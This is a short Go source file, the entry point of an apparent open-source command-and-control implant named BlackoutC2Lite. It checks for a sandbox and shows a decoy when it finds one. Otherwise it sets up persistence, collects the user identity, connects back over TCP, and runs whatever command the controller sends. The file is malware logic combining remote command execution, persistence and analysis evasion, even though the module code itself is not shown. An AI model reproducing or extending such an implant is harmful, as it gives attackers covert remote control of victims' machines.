package main

import (
	"BlackoutC2Lite.linux/Core/Transports/tcp"
	"BlackoutC2Lite.linux/Modules/Execution/Whoami"
	"BlackoutC2Lite.linux/Modules/persistence"

	"BlackoutC2Lite.linux/Modules/Execution"
	"BlackoutC2Lite.linux/Modules/Stealth/AntiSandbox"
	
	"fmt"
)

func main() {
	fmt.Println("hi this is open source c2 tool. this is a test.")
	if AntiSandbox.Checksandbox() {
		// yes its little evil .
		fmt.Println("oh...")
		AntiSandbox.Calulator()
	} else {
		linux.Persistence()
		Whoami.Whoami()
		tcp.TcpSend()
		tcp.ConnectAndListen()
		// yes  ı know ı realy bad write
		commandsinputs := tcp.GetLastMessage().Text
		execution.CommandRunApp(commandsinputs)

		

	
	}
}